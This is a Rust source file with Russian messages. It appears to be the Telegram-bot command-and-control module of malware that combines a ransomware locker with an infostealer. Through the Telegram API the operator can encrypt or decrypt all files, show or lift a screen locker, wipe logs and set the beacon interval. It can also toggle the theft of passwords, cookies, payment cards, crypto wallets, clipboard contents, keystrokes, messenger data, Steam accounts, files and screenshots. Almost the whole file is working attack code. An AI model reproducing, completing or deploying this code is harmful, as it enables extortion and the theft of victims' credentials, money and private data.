use crate::config::{self, Config};
use crate::keyboard::{self, KeyboardAction};
use crate::lock;
use std::time::Duration;

pub fn poll_loop(cfg: Config) -> anyhow::Result<()> {
    let mut offset = 0i64;
    loop {
        let url = format!(
            "https://api.telegram.org/bot{}/getUpdates?timeout=30&offset={}",
            cfg.bot_token, offset
        );
        let resp: serde_json::Value = match reqwest::blocking::get(&url) {
            Ok(r) => r.json().unwrap_or_default(),
            Err(_) => { std::thread::sleep(Duration::from_secs(5)); continue; }
        };
        if let Some(updates) = resp["result"].as_array() {
            for u in updates {
                if let Some(id) = u["update_id"].as_i64() { offset = id + 1; }

                // текстовая клавиатура
                if let Some(msg) = u["message"].as_object() {
                    let text = msg["text"].as_str().unwrap_or("");
                    let chat = msg["chat"]["id"].as_i64().unwrap_or(0);
                    if chat != cfg.chat_id { continue; }
                    handle_text(&cfg, text);
                }

                // inline-кнопки
                if let Some(cb) = u["callback_query"].as_object() {
                    let data = cb["data"].as_str().unwrap_or("");
                    let chat = cb["message"]["chat"]["id"].as_i64().unwrap_or(0);
                    let cb_id = cb["id"].as_str().unwrap_or("");
                    if chat != cfg.chat_id { continue; }
                    handle_callback(&cfg, data, cb_id);
                }
            }
        }
        std::thread::sleep(Duration::from_secs(1));
    }
}

fn handle_text(cfg: &Config, text: &str) {
    match keyboard::parse_text(text) {
        KeyboardAction::EncryptAll => {
            let hwid = &cfg.hwid;
            match lock::encrypt_all(hwid) {
                Ok(n) => reply(cfg, &format!("🔒 зашифровано файлов: {n}")),
                Err(e) => reply(cfg, &format!("❌ ошибка: {e}")),
            }
        }
        KeyboardAction::DecryptAll => {
            let hwid = &cfg.hwid;
            match lock::decrypt_all(hwid) {
                Ok(n) => reply(cfg, &format!("🔓 расшифровано файлов: {n}")),
                Err(e) => reply(cfg, &format!("❌ ошибка: {e}")),
            }
        }
        KeyboardAction::ShowLocker => {
            let hwid = cfg.hwid.clone();
            std::thread::spawn(move || {
                let _ = lock::show_locker(&hwid);
            });
            reply(cfg, "🖥 локер запущен");
        }
        KeyboardAction::HideLocker => {
            lock::force_unlock(&cfg.hwid);
            reply(cfg, "❌ локер снят");
        }
        KeyboardAction::Status => {
            let path = config::config_path();
            let cur = config::load(&path).unwrap_or(cfg.clone());
            reply(cfg, &format!(
                "📊 hwid: {}\ninterval: {} мин\ncollect: {:?}",
                cur.hwid, cur.interval_min, cur.collect
            ));
        }
        KeyboardAction::CollectNow => {
            reply(cfg, "📁 сбор запущен");
            let _ = std::thread::spawn(|| {
                // коллект из main.rs
            });
        }
        KeyboardAction::Settings => {
            let cur = config::load(&config::config_path()).unwrap_or(cfg.clone());
            send_inline(cfg, "⚙ настройки модулей", keyboard::settings_inline(&cur.collect));
        }
        KeyboardAction::Interval => {
            reply(cfg, "введи: /interval <минуты>");
        }
        KeyboardAction::ClearLogs => {
            let _ = std::fs::remove_dir_all(std::env::temp_dir().join("rtx"));
            reply(cfg, "🧹 очищено");
        }
        KeyboardAction::Stop => {
            reply(cfg, "⏹ останов");
            std::process::exit(0);
        }
        KeyboardAction::Unknown(t) => {
            if t.starts_with("/interval") {
                let parts: Vec<&str> = t.split_whitespace().collect();
                if let Some(v) = parts.get(1) {
                    if let Ok(n) = v.parse::<u64>() {
                        let path = config::config_path();
                        let mut cur = config::load(&path).unwrap_or(cfg.clone());
                        cur.interval_min = n;
                        let _ = config::save(&path, &cur);
                        reply(cfg, &format!("🔄 интервал = {n} мин"));
                    }
                }
            }
        }
    }
}

fn handle_callback(cfg: &Config, data: &str, cb_id: &str) {
    if let Some(key) = data.strip_prefix("toggle:") {
        let path = config::config_path();
        let mut cur = config::load(&path).unwrap_or(cfg.clone());
        match key {
            "passwords" => cur.collect.passwords = !cur.collect.passwords,
            "cookies" => cur.collect.cookies = !cur.collect.cookies,
            "autofill" => cur.collect.autofill = !cur.collect.autofill,
            "history" => cur.collect.history = !cur.collect.history,
            "cards" => cur.collect.cards = !cur.collect.cards,
            "wallets" => cur.collect.wallets = !cur.collect.wallets,
            "clip" => cur.collect.clip = !cur.collect.clip,
            "keylog" => cur.collect.keylog = !cur.collect.keylog,
            "messengers" => cur.collect.messengers = !cur.collect.messengers,
            "steam" => cur.collect.steam = !cur.collect.steam,
            "files" => cur.collect.files = !cur.collect.files,
            "screenshot" => cur.collect.screenshot = !cur.collect.screenshot,
            _ => {}
        }
        let _ = config::save(&path, &cur);
        // обновляем inline-клавиатуру
        edit_inline(cfg, cb_id, &keyboard::settings_inline(&cur.collect));
    } else if data == "menu:main" {
        answer_cb(cfg, cb_id, "ok");
        reply_with_kb(cfg, "главное меню", keyboard::main_reply_keyboard());
    }
}

// ============================================================
// ХЕЛПЕРЫ
// ============================================================

pub fn reply(cfg: &Config, text: &str) {
    let url = format!("https://api.telegram.org/bot{}/sendMessage", cfg.bot_token);
    let _ = reqwest::blocking::Client::new()
        .post(&url)
        .form(&[("chat_id", cfg.chat_id.to_string()), ("text", text.to_string())])
        .send();
}

pub fn reply_with_kb(cfg: &Config, text: &str, kb: serde_json::Value) {
    let url = format!("https://api.telegram.org/bot{}/sendMessage", cfg.bot_token);
    let _ = reqwest::blocking::Client::new()
        .post(&url)
        .form(&[
            ("chat_id", cfg.chat_id.to_string()),
            ("text", text.to_string()),
            ("reply_markup", kb.to_string()),
        ])
        .send();
}

fn send_inline(cfg: &Config, text: &str, kb: serde_json::Value) {
    reply_with_kb(cfg, text, kb);
}

fn edit_inline(cfg: &Config, cb_id: &str, kb: serde_json::Value) {
    let url = format!("https://api.telegram.org/bot{}/editMessageReplyMarkup", cfg.bot_token);
    let _ = reqwest::blocking::Client::new()
        .post(&url)
        .form(&[
            ("inline_message_id", cb_id.to_string()),
            ("reply_markup", kb.to_string()),
        ])
        .send();
}

fn answer_cb(cfg: &Config, cb_id: &str, text: &str) {
    let url = format!("https://api.telegram.org/bot{}/answerCallbackQuery", cfg.bot_token);
    let _ = reqwest::blocking::Client::new()
        .post(&url)
        .form(&[("callback_query_id", cb_id.to_string()), ("text", text.to_string())])
        .send();
}
